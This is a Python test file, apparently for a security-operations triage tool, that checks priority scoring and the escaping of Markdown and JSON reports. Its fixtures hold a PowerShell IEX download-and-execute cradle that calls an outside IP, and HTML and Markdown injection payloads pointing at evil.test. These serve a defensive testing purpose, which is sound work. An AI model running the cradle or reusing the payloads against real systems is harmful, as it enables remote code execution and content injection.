"""Pruebas de ``reporter.py``: prioridad transparente, Markdown/JSON y contenido no confiable."""

from __future__ import annotations

import json
import random
import re
import time
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import pytest

from automation.tests.alert_factory import (
    OTHER_PUBLIC_IP,
    PUBLIC_IP,
    SHA256_A,
    encode_powershell,
    lsass_alert,
    make_alert,
    powershell_alert,
    registry_alert,
    ssh_alert,
)
from automation.tests.helpers import cti_result, make_item
from automation.triage_engine.cti_client import CTIEnricher, CTISummary
from automation.triage_engine.ingestion import IngestionStats
from automation.triage_engine.playbook import (
    DEFAULT_HEADINGS,
    PLAYBOOK_RELATIVE_PATH,
    TABLE_PRIORITY,
    PlaybookRef,
    github_slug,
)
from automation.triage_engine.reporter import (
    PRIORITY_LABELS,
    SSH_SUCCESS_RULES,
    BatchContext,
    TriageItem,
    TriageReport,
    build_report,
    compute_priority,
    escape_outside_code,
    level_priority,
    md_cell,
    md_code,
    md_fence,
    render_json,
    render_markdown,
    save_reports,
)

REF_LINKED = PlaybookRef(f"../../{PLAYBOOK_RELATIVE_PATH}", DEFAULT_HEADINGS)
REF_UNLINKED = PlaybookRef(None, DEFAULT_HEADINGS)


def priority_of(item: TriageItem, batch: list[TriageItem] | None = None) -> str:
    return compute_priority(item, batch if batch is not None else [item]).code


def report_for(
    items: list[TriageItem],
    *,
    notes: tuple[str, ...] = (),
    summary: CTISummary | None = None,
    stats: IngestionStats | None = None,
) -> TriageReport:
    return build_report(
        items,
        stats or IngestionStats(len(items), 0, 0, 0, len(items)),
        input_name="lote.jsonl",
        min_level=10,
        cti_summary=summary or CTIEnricher(offline=True).summary(),
        ingestion_seconds=0.002,
        batch_started=time.perf_counter(),
        notes=notes,
    )


def strip_code(markdown: str) -> str:
    """Quita bloques cercados y fragmentos de código: lo que queda es texto interpretable."""
    without_fences = re.sub(r"(`{3,}).*?\1", "", markdown, flags=re.DOTALL)
    return re.sub(r"(`+).+?\1", "", without_fences)


# ----------------------------------------------------------------------------- prioridad


@pytest.mark.parametrize(
    ("level", "expected"),
    [(15, "P1"), (14, "P1"), (13, "P2"), (12, "P2"), (11, "P3"), (10, "P3"), (9, "P4"), (0, "P4")],
)
def test_level_scale(level: int, expected: str) -> None:
    assert level_priority(level) == expected


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        (lsass_alert(), "P1"),  # 100002
        (powershell_alert("powershell -c 1"), "P2"),  # 100001
        (registry_alert(), "P3"),  # 100003
        (ssh_alert("100005"), "P3"),
        (ssh_alert("100015"), "P3"),
    ],
)
def test_base_priority_follows_the_playbook_table(raw: dict[str, Any], expected: str) -> None:
    item = make_item(raw)
    decision = compute_priority(item, [item])
    assert decision.code == expected
    assert "tabla de prioridad inicial del playbook" in decision.steps[0]
    assert len(decision.steps) == 1


@pytest.mark.parametrize(("level", "expected"), [(15, "P1"), (12, "P2"), (10, "P3"), (7, "P4")])
def test_base_priority_of_native_rules_follows_the_level_scale(level: int, expected: str) -> None:
    item = make_item(make_alert("92213", level, mitre=("T1105",)))
    decision = compute_priority(item, [item])
    assert decision.code == expected
    assert "escala por rule.level" in decision.steps[0]


def test_malicious_reputation_raises_one_level_and_is_explained() -> None:
    item = make_item(registry_alert(), [cti_result("malicious", score=97)])

    decision = compute_priority(item, [item])

    assert decision.code == "P2"
    assert "reputación maliciosa en AbuseIPDB" in decision.steps[-1]
    assert "97" in decision.steps[-1]


def test_cached_malicious_reputation_also_counts() -> None:
    item = make_item(registry_alert(), [cti_result("malicious", status="cached")])
    assert priority_of(item) == "P2"


@pytest.mark.parametrize(
    "result",
    [
        cti_result("suspicious"),
        cti_result("clean", score=0),
        cti_result("malicious", status="rate_limited"),
        cti_result("malicious", status="skipped_no_key"),
        cti_result("unverified", status="network_error", score=None),
    ],
    ids=["suspicious", "clean", "malicious-but-rate-limited", "skipped", "network-error"],
)
def test_only_confirmed_malicious_reputation_changes_the_priority(result: Any) -> None:
    item = make_item(registry_alert(), [result])
    assert priority_of(item) == "P3"


def test_priority_never_goes_above_p1() -> None:
    item = make_item(lsass_alert(), [cti_result("malicious")])
    assert priority_of(item) == "P1"


def test_recurrence_within_24h_raises_the_priority() -> None:
    earlier = make_item(
        powershell_alert("powershell -c 1", timestamp="2026-12-01T10:00:00.000+0000")
    )
    later = make_item(registry_alert(timestamp="2026-12-02T09:59:59.000+0000"))

    decision = compute_priority(later, [earlier, later])

    assert decision.code == "P2"
    assert "otra alerta de la tabla del playbook (regla 100001" in decision.steps[1]
    assert priority_of(earlier, [earlier, later]) == "P2"  # la anterior no se ve afectada


def test_recurrence_requires_the_same_endpoint_and_the_24h_window() -> None:
    base = registry_alert(timestamp="2026-12-02T12:00:00.000+0000")
    too_old = powershell_alert("powershell -c 1", timestamp="2026-12-01T11:59:59.000+0000")
    other_agent = powershell_alert(
        "powershell -c 1",
        timestamp="2026-12-02T11:00:00.000+0000",
        agent_id="004",
        agent_name="otro",
    )
    simultaneous = powershell_alert("powershell -c 1", timestamp="2026-12-02T12:00:00.000+0000")
    later = powershell_alert("powershell -c 1", timestamp="2026-12-02T12:30:00.000+0000")
    item = make_item(base)

    for other in (too_old, other_agent, simultaneous, later):
        assert priority_of(item, [make_item(other), item]) == "P3"


def test_recurrence_only_counts_alerts_from_the_playbook_table() -> None:
    native = make_alert("92057", 12, timestamp="2026-12-02T10:00:00.000+0000", mitre=("T1059.001",))
    item = make_item(registry_alert(timestamp="2026-12-02T12:00:00.000+0000"))
    assert priority_of(item, [make_item(native), item]) == "P3"


def test_recurrence_includes_the_same_rule_as_the_playbook_says_literally() -> None:
    first = make_item(ssh_alert(timestamp="2026-12-03T05:20:07.471+0000"))
    second = make_item(ssh_alert(timestamp="2026-12-03T05:20:25.490+0000"))

    assert priority_of(first, [first, second]) == "P3"
    assert priority_of(second, [first, second]) == "P2"


def test_recurrence_needs_known_timestamps_and_a_scenario() -> None:
    no_time = registry_alert()
    no_time.pop("timestamp")
    earlier = make_item(
        powershell_alert("powershell -c 1", timestamp="2026-12-01T10:00:00.000+0000")
    )
    assert priority_of(make_item(no_time), [earlier, make_item(no_time)]) == "P3"

    unmapped = make_item(make_alert("5710", 10, timestamp="2026-12-01T12:00:00.000+0000", mitre=()))
    assert priority_of(unmapped, [earlier, unmapped]) == "P3"


@pytest.mark.parametrize("success_rule", ["5715", "40112"])
def test_ssh_success_after_failures_forces_p1(success_rule: str) -> None:
    attack = make_item(ssh_alert(timestamp="2026-12-03T05:20:07.000+0000"))
    success = make_item(
        make_alert(
            success_rule,
            3,
            timestamp="2026-12-03T05:21:00.000+0000",
            agent_id="002",
            agent_name="soc-linux-endpoint",
            data={"srcip": "172.19.0.6", "dstuser": "root"},
            mitre=(),
        )
    )

    decision = compute_priority(attack, [attack, success])

    assert decision.code == "P1"
    assert f"regla {success_rule}" in decision.steps[-1]


def test_ssh_success_must_be_later_from_the_same_ip_and_endpoint() -> None:
    attack = make_item(ssh_alert(timestamp="2026-12-03T05:20:07.000+0000"))

    def success(**overrides: Any) -> TriageItem:
        values: dict[str, Any] = {
            "timestamp": "2026-12-03T05:21:00.000+0000",
            "agent_id": "002",
            "data": {"srcip": "172.19.0.6"},
            "mitre": (),
        }
        values.update(overrides)
        return make_item(make_alert("5715", 3, **values))

    for other in (
        success(timestamp="2026-12-03T05:19:00.000+0000"),  # anterior a la alerta
        success(data={"srcip": "172.19.0.99"}),  # otra IP
        success(agent_id="003", agent_name="otro"),  # otro endpoint
        success(data={}),  # sin IP
    ):
        assert priority_of(attack, [attack, other]) == "P3"


def test_ssh_success_logic_does_not_apply_to_other_scenarios() -> None:
    item = make_item(registry_alert(timestamp="2026-12-03T05:20:07.000+0000"))
    success = make_item(
        make_alert("5715", 3, timestamp="2026-12-03T05:21:00.000+0000", data={"srcip": "1.1.1.1"})
    )
    assert priority_of(item, [item, success]) == "P3"


def test_steps_are_listed_in_order_for_a_combined_case() -> None:
    earlier = make_item(
        powershell_alert("powershell -c 1", timestamp="2026-12-02T08:00:00.000+0000")
    )
    item = make_item(
        registry_alert(timestamp="2026-12-02T12:00:00.000+0000"), [cti_result("malicious")]
    )

    decision = compute_priority(item, [earlier, item])

    assert decision.code == "P1"
    assert [step.split(":")[0] for step in decision.steps] == ["Base P3", "+1 → P2", "+1 → P1"]


# -------------------------------------------------------------------------- construcción


def test_report_builds_tickets_timings_and_cti_totals() -> None:
    items = [
        make_item(
            ssh_alert(srcip="172.19.0.6", timestamp="2026-12-03T05:20:07.000+0000"), seconds=0.01
        ),
        make_item(
            ssh_alert(srcip="172.19.0.6", timestamp="2026-12-03T05:20:25.000+0000"), seconds=0.03
        ),
        make_item(lsass_alert(), seconds=0.02),
    ]

    report = report_for(items)

    assert [t.index for t in report.tickets] == [1, 2, 3]
    assert [t.priority for t in report.tickets] == ["P3", "P2", "P1"]
    times = [t.processing_seconds for t in report.tickets]
    assert all(t >= s for t, s in zip(times, (0.01, 0.03, 0.02), strict=True))
    assert report.timing.per_alert_max_seconds == max(times)
    assert report.timing.per_alert_median_seconds == sorted(times)[1]
    assert report.timing.per_alert_mean_seconds == pytest.approx(sum(times) / 3, abs=2e-6)
    assert report.timing.triage_total_seconds == pytest.approx(sum(times), abs=3e-6)
    assert report.timing.batch_total_seconds > 0
    assert report.cti["non_public_ips_discarded"] == 1  # una IP distinta...
    assert report.cti["non_public_ip_occurrences"] == 2  # ...vista en dos tickets
    assert report.tickets[0].priority_label == PRIORITY_LABELS["P3"]


def test_oversized_identifiers_are_capped_in_the_ticket() -> None:
    raw = ssh_alert(agent_name="A" * 1000)
    raw["id"] = "9" * 1000

    (ticket,) = report_for([make_item(raw)]).tickets

    assert len(ticket.agent_name) == 120
    assert len(ticket.alert_id) == 120


def test_empty_report_has_zero_timings() -> None:
    report = report_for([], stats=IngestionStats(3, 1, 1, 1, 0))

    assert report.tickets == []
    assert (report.timing.per_alert_mean_seconds, report.timing.per_alert_max_seconds) == (0.0, 0.0)
    assert report.stats["malformed_records"] == 1


def test_ticket_carries_scenario_findings_and_serializable_iocs() -> None:
    script = encode_powershell(
        "IEX (New-Object Net.WebClient).DownloadString('http://45.33.32.156/a')"
    )
    item = make_item(powershell_alert(f"powershell -enc {script}"))

    (ticket,) = report_for([item]).tickets

    assert ticket.scenario is not None
    assert ticket.scenario["section"] == "3.2"
    assert ticket.scenario["matched_by"] == "regla"
    assert ticket.scenario["exception"] is None
    assert ticket.scenario["analysis"]
    assert ticket.scenario["response"]
    assert {f["code"] for f in ticket.findings} >= {"ps_decoded_risky_content"}
    assert ticket.iocs["public_ips"] == [OTHER_PUBLIC_IP]
    assert ticket.rule_origin == "regla local del laboratorio"
    json.dumps(ticket.iocs)


def test_exception_rule_ticket_includes_the_exception_profile() -> None:
    item = make_item(lsass_alert(rule_id="100018", level=10))

    (ticket,) = report_for([item]).tickets

    assert ticket.scenario is not None
    assert ticket.scenario["matched_by"] == "excepción"
    assert ticket.scenario["exception"]["rule_id"] == "100018"
    assert ticket.rule_origin == "excepción de calibración (Fase 5)"


# ------------------------------------------------------------------------------ JSON


def test_json_report_is_valid_and_complete() -> None:
    report = report_for([make_item(registry_alert()), make_item(lsass_alert())], notes=("nota",))

    text = render_json(report)
    data = json.loads(text)

    assert text.endswith("\n")
    assert "\r" not in text
    assert data["schema_version"] == "1.0"
    assert data["tool_version"] == "1.0.0"
    assert data["input_name"] == "lote.jsonl"
    assert data["notes"] == ["nota"]
    assert set(data["timing"]) == {
        "ingestion_seconds",
        "per_alert_mean_seconds",
        "per_alert_median_seconds",
        "per_alert_max_seconds",
        "triage_total_seconds",
        "batch_total_seconds",
    }
    assert len(data["tickets"]) == 2
    assert {"priority", "priority_steps", "findings", "iocs", "cti_results", "scenario"} <= set(
        data["tickets"][0]
    )
    assert re.fullmatch(r"\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z", data["generated_at_utc"])


# --------------------------------------------------------------------------- Markdown


def test_markdown_lists_rule_priority_playbook_links_and_the_four_nist_phases() -> None:
    report = report_for([make_item(lsass_alert(), [])])

    markdown = render_markdown(report, REF_LINKED)

    assert "Regla `100002`" in markdown
    assert "P1 — crítica" in markdown
    anchor = github_slug(DEFAULT_HEADINGS["3.1"])
    assert f"(../../{PLAYBOOK_RELATIVE_PATH}#{anchor})" in markdown
    assert f"(../../{PLAYBOOK_RELATIVE_PATH}#{github_slug(DEFAULT_HEADINGS['1'])})" in markdown
    assert f"(../../{PLAYBOOK_RELATIVE_PATH}#{github_slug(DEFAULT_HEADINGS['4'])})" in markdown
    for phase in (
        "**Preparación**",
        "**Detección y análisis, L1**",
        "**Contención, erradicación y recuperación, L2/IR**",
        "**Actividad post-incidente**",
    ):
        assert phase in markdown
    assert "NIST SP 800-61" in markdown


@pytest.mark.parametrize(
    ("raw", "section"),
    [
        (powershell_alert("powershell -c 1"), "3.2"),
        (lsass_alert(), "3.1"),
        (registry_alert(), "3.3"),
        (ssh_alert("100005"), "3.5"),
        (ssh_alert("100015"), "3.5"),
        (make_alert("100004", 10, mitre=("T1053.005",)), "3.4"),
        (make_alert("100014", 10, mitre=("T1053.005",)), "3.4"),
        (lsass_alert(rule_id="100019", level=10), "3.1"),
        (registry_alert(rule_id="100017", level=10), "3.3"),
        (make_alert("92213", 15, mitre=("T1105",)), "2"),
    ],
)
def test_every_documented_rule_links_to_its_playbook_section(
    raw: dict[str, Any], section: str
) -> None:
    markdown = render_markdown(report_for([make_item(raw)]), REF_LINKED)
    anchor = github_slug(DEFAULT_HEADINGS[section])
    assert f"#{anchor})" in markdown


def test_markdown_without_a_link_target_degrades_to_plain_references() -> None:
    markdown = render_markdown(report_for([make_item(registry_alert())]), REF_UNLINKED)
    assert f"`{PLAYBOOK_RELATIVE_PATH}`" in markdown
    assert "](../" not in markdown
    assert "§3.3" in markdown


def test_markdown_states_honestly_that_no_external_query_happened() -> None:
    items = [
        make_item(ssh_alert(srcip="172.19.0.6")),
        make_item(powershell_alert("powershell -c 1")),
    ]
    enricher = CTIEnricher(offline=False)
    for item in items:
        for digest in item.iocs.sha256_hashes:
            enricher.enrich_sha256(digest)

    markdown = render_markdown(report_for(items, summary=enricher.summary()), REF_LINKED)

    assert "No se realizó ninguna consulta CTI externa" in markdown
    assert "1 distinta(s)" in markdown  # la IP 172.19.0.6 descartada
    assert "omitidos por falta de clave: 1" in markdown
    assert "Degradado" in markdown
    assert "| `sin clave de API` |" in markdown  # el estado de cada proveedor sin clave
    assert "Sin indicadores elegibles" in markdown  # el ticket SSH


def test_markdown_reports_the_lookups_that_did_happen() -> None:
    enricher = CTIEnricher(offline=True)
    item = make_item(powershell_alert("powershell -c 1"), [cti_result("malicious", score=95)])
    summary = enricher.summary()
    summary.external_lookups = 2  # el lote registró consultas reales en los proveedores
    summary.providers[0].stats.network_lookups = 2
    summary.providers[0].stats.http_requests = 3

    markdown = render_markdown(report_for([item], summary=summary), REF_LINKED)

    assert "Se realizaron **2** consulta(s) externa(s) (3 petición(es) HTTP" in markdown
    assert "No se realizó ninguna consulta" not in markdown
    assert "| `AbuseIPDB` | `185.220.101.42` | consulta correcta | malicioso |" in markdown


def test_markdown_shows_measured_times_and_the_ingestion_summary() -> None:
    report = report_for([make_item(registry_alert())], stats=IngestionStats(9, 2, 1, 5, 1))

    markdown = render_markdown(report, REF_LINKED)

    assert "| Registros leídos del origen | 9 |" in markdown
    assert "| JSON malformado (omitidos sin interrumpir el proceso) | 2 |" in markdown
    assert "| **Triaje por alerta, media** |" in markdown
    assert f"{report.timing.per_alert_mean_seconds:.6f}" in markdown
    assert f"{report.tickets[0].processing_seconds:.6f} s" in markdown
    assert "`rule.level >= 10`" in markdown
    assert "`lote.jsonl`" in markdown


def test_markdown_without_alerts() -> None:
    markdown = render_markdown(report_for([], stats=IngestionStats(4, 4, 0, 0, 0)), REF_LINKED)

    assert "No hay alertas con severidad igual o superior al umbral" in markdown
    assert "## 3. Metodología y límites" in markdown
    assert "Ticket" not in markdown


def test_markdown_decoded_powershell_block_and_command_fences() -> None:
    script = 'Write-Output "SOC"'
    markdown = render_markdown(
        report_for([make_item(powershell_alert(f"powershell -enc {encode_powershell(script)}"))]),
        REF_LINKED,
    )

    assert f"```powershell\n{script}\n```" in markdown
    assert "Decodificación defensiva de `-enc`" in markdown
    assert "solo en memoria" in markdown


def test_exception_rule_markdown_explains_the_exception() -> None:
    markdown = render_markdown(
        report_for([make_item(lsass_alert(rule_id="100020", level=10))]), REF_LINKED
    )
    assert "excepción de calibración de la Fase 5" in markdown
    assert "taskhostw.exe" in markdown


def test_untrusted_content_cannot_inject_markdown_or_html() -> None:
    payload = (
        "![pixel](http://evil.test/p.png) [clic](http://evil.test/c) <script>alert(1)</script> "
        "<img src=http://evil.test/i.png> ``` ## encabezado falso | a | b |"
    )
    raw = powershell_alert(f"powershell.exe -c {payload}", sha256=None)
    raw["rule"]["description"] = f"Descripción {payload}"
    raw["agent"]["name"] = f"host|{payload}"
    raw["data"]["win"]["eventdata"]["user"] = payload.replace("\\", "/")
    item = make_item(raw)

    markdown = render_markdown(report_for([item], notes=(payload,)), REF_LINKED)
    outside_code = strip_code(markdown)

    assert (
        "evil.test" not in outside_code.replace("&lt;", "<").replace("&gt;", ">").split("Notas")[0]
    )
    for line in markdown.splitlines():
        assert not line.startswith("## encabezado falso")
    assert "<script>" not in outside_code
    assert "\\|" in markdown  # las tuberías dentro de celdas van escapadas


def test_html_is_escaped_outside_code_spans_only() -> None:
    assert (
        escape_outside_code("a < b & `c > d` y <i>x</i>")
        == "a &lt; b &amp; `c > d` y &lt;i&gt;x&lt;/i&gt;"
    )
    assert escape_outside_code("``con ` dentro > x`` > fuera") == "``con ` dentro > x`` &gt; fuera"
    assert escape_outside_code("sin código <b>") == "sin código &lt;b&gt;"
    assert escape_outside_code("acento ` suelto > x") == "acento ` suelto &gt; x"


def test_operator_notes_are_html_escaped() -> None:
    notes = ("Entrada <b>sanitizada</b>\nlínea 2", "Umbral `rule.level >= 10` & más")
    markdown = render_markdown(report_for([make_item(registry_alert())], notes=notes), REF_LINKED)
    assert "> **Notas del operador**" in markdown
    assert "> - Entrada &lt;b&gt;sanitizada&lt;/b&gt; línea 2" in markdown
    assert "> - Umbral `rule.level >= 10` &amp; más" in markdown  # el código se deja intacto


def test_control_characters_never_reach_the_report() -> None:
    raw = powershell_alert("powershell.exe -c \x1b[31mrojo\x1b[0m\x07", sha256=None)
    markdown = render_markdown(report_for([make_item(raw)]), REF_LINKED)
    assert "\x1b" not in markdown
    assert "\x07" not in markdown


def test_report_never_contains_absolute_local_paths(tmp_path: Path) -> None:
    report = build_report(
        [make_item(registry_alert())],
        IngestionStats(1, 0, 0, 0, 1),
        input_name=Path(tmp_path / "alertas.jsonl").name,
        min_level=10,
        cti_summary=CTIEnricher(offline=True).summary(),
        ingestion_seconds=0.0,
        batch_started=time.perf_counter(),
    )

    for text in (render_markdown(report, REF_LINKED), render_json(report)):
        assert str(tmp_path) not in text
        assert "C:\\Users\\" not in text.replace("\\\\", "\\") or "corp_user" in text


# ----------------------------------------------------------------------- utilidades


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        ("simple", "`simple`"),
        ("con `acento` dentro", "``con `acento` dentro``"),
        ("con `acento`", "`` con `acento` ``"),
        ("`empieza", "`` `empieza ``"),
        ("termina`", "`` termina` ``"),
        ("dos ``seguidos``", "``` dos ``seguidos`` ```"),
        ("línea 1\nlínea 2\r\n  3", "`línea 1 línea 2 3`"),
        ("", "—"),
        ("   ", "—"),
        (None, "`None`"),
    ],
)
def test_md_code(value: object, expected: str) -> None:
    assert md_code(value) == expected


def test_md_cell_escapes_pipes() -> None:
    assert md_cell("a|b") == "`a\\|b`"


def test_md_fence_uses_a_longer_delimiter_than_the_content() -> None:
    lines = md_fence("antes\n```\npeligro\n````\n", "text")
    assert lines[0] == "`````text"
    assert lines[-1] == "`````"
    assert "peligro" in lines


# --------------------------------------------------------------------------- escritura


def test_save_reports_writes_utf8_without_bom_and_with_lf(tmp_path: Path) -> None:
    report = report_for([make_item(registry_alert(description="Persistencia — acción"))])
    out = tmp_path / "salida" / "anidada"

    markdown_path, json_path = save_reports(report, REF_UNLINKED, out, "informe")

    assert (markdown_path.name, json_path.name) == ("informe.md", "informe.json")
    for path in (markdown_path, json_path):
        data = path.read_bytes()
        assert not data.startswith(b"\xef\xbb\xbf")
        assert b"\r" not in data
        assert data.endswith(b"\n")
    assert (
        "Persistencia — acción"
        in json.loads(json_path.read_text(encoding="utf-8"))["tickets"][0]["rule_description"]
    )


def test_batch_context_matches_a_brute_force_search_on_random_batches() -> None:
    rng = random.Random(20261203)
    rules = ["100001", "100003", "100005", "5715", "40112", "92057", "5710"]
    base = datetime(2026, 12, 1, tzinfo=UTC)
    items: list[TriageItem] = []
    for _ in range(250):
        moment = base + timedelta(minutes=rng.randrange(0, 60 * 24 * 4))
        rule = rng.choice(rules)
        raw = make_alert(
            rule,
            rng.choice([3, 10, 12]),
            timestamp=moment.strftime("%Y-%m-%dT%H:%M:%S.000+0000"),
            agent_id=rng.choice(["001", "002", ""]),
            agent_name=rng.choice(["vm-a", "vm-b"]),
            data={"srcip": rng.choice(["172.19.0.6", "172.19.0.7", ""])},
            mitre=rng.choice([("T1110.001",), ()]),
        )
        items.append(make_item(raw))
    context = BatchContext(items)

    def endpoint(item: TriageItem) -> str:
        return item.alert.agent_id or item.alert.agent_name

    for item in items:
        moment = item.alert.timestamp
        assert moment is not None
        window = [
            other.alert.timestamp
            for other in items
            if other.alert.rule_id in TABLE_PRIORITY
            and endpoint(other) == endpoint(item)
            and other.alert.timestamp is not None
            and moment - timedelta(hours=24) <= other.alert.timestamp < moment
        ]
        previous = context.previous_table_alert(item)
        assert (previous.alert.timestamp if previous else None) == (max(window) if window else None)

        source_ip = item.alert.raw["data"]["srcip"]
        later = [
            other.alert.timestamp
            for other in items
            if other.alert.rule_id in SSH_SUCCESS_RULES
            and endpoint(other) == endpoint(item)
            and other.alert.raw["data"]["srcip"] == source_ip
            and other.alert.timestamp is not None
            and other.alert.timestamp >= moment
        ]
        success = context.later_ssh_success(item)
        expected = min(later) if later and source_ip else None
        assert (success.alert.timestamp if success else None) == expected


def test_recurrence_falls_back_to_the_agent_name_when_ids_are_missing() -> None:
    earlier = powershell_alert(
        "powershell -c 1", timestamp="2026-12-02T08:00:00.000+0000", agent_id="", agent_name="vm-a"
    )
    later = registry_alert(timestamp="2026-12-02T12:00:00.000+0000", agent_id="", agent_name="vm-a")
    other = registry_alert(timestamp="2026-12-02T12:00:00.000+0000", agent_id="", agent_name="vm-b")

    assert priority_of(make_item(later), [make_item(earlier), make_item(later)]) == "P2"
    assert priority_of(make_item(other), [make_item(earlier), make_item(other)]) == "P3"


def test_cti_table_explains_unknown_hashes_and_quota_failures() -> None:
    unknown = cti_result("unknown_hash", provider="VirusTotal", indicator=SHA256_A, score=0)
    unknown.summary = {"found_in_virustotal": False}
    limited = cti_result("unverified", status="rate_limited", score=None)
    limited.detail = "HTTP 429: límite de tasa o cuota agotada en AbuseIPDB"
    item = make_item(powershell_alert("powershell -c 1"), [unknown, limited])

    markdown = render_markdown(report_for([item]), REF_LINKED)

    assert "sin registro en VirusTotal" in markdown
    assert "hash desconocido para el proveedor" in markdown
    assert "límite de tasa (HTTP 429)" in markdown
    assert "HTTP 429: límite de tasa o cuota agotada en AbuseIPDB" in markdown


def test_long_commands_and_decoded_scripts_are_flagged_as_truncated_with_indicators() -> None:
    long_script = "IEX 'x'; Write-Output '" + "y" * 2500 + "'"
    command = f"powershell.exe -ExecutionPolicy Bypass -enc {encode_powershell(long_script)}"
    command += " " + "z" * 2500
    item = make_item(powershell_alert(command, sha256=None))

    markdown = render_markdown(report_for([item]), REF_LINKED)

    assert markdown.count("_Texto recortado en el informe._") == 2
    assert "Indicadores: Parámetro -EncodedCommand" in markdown
    assert "Indicadores en el contenido: Ejecución dinámica (IEX / Invoke-Expression)" in markdown


def test_ticket_sections_report_hashes_with_cti_results() -> None:
    item = make_item(
        powershell_alert("powershell -c 1"),
        [cti_result("malicious", provider="VirusTotal", indicator=SHA256_A, score=21)],
    )
    markdown = render_markdown(report_for([item]), REF_LINKED)
    assert f"`{SHA256_A}`" in markdown
    assert "| `VirusTotal` |" in markdown
    assert PUBLIC_IP not in markdown
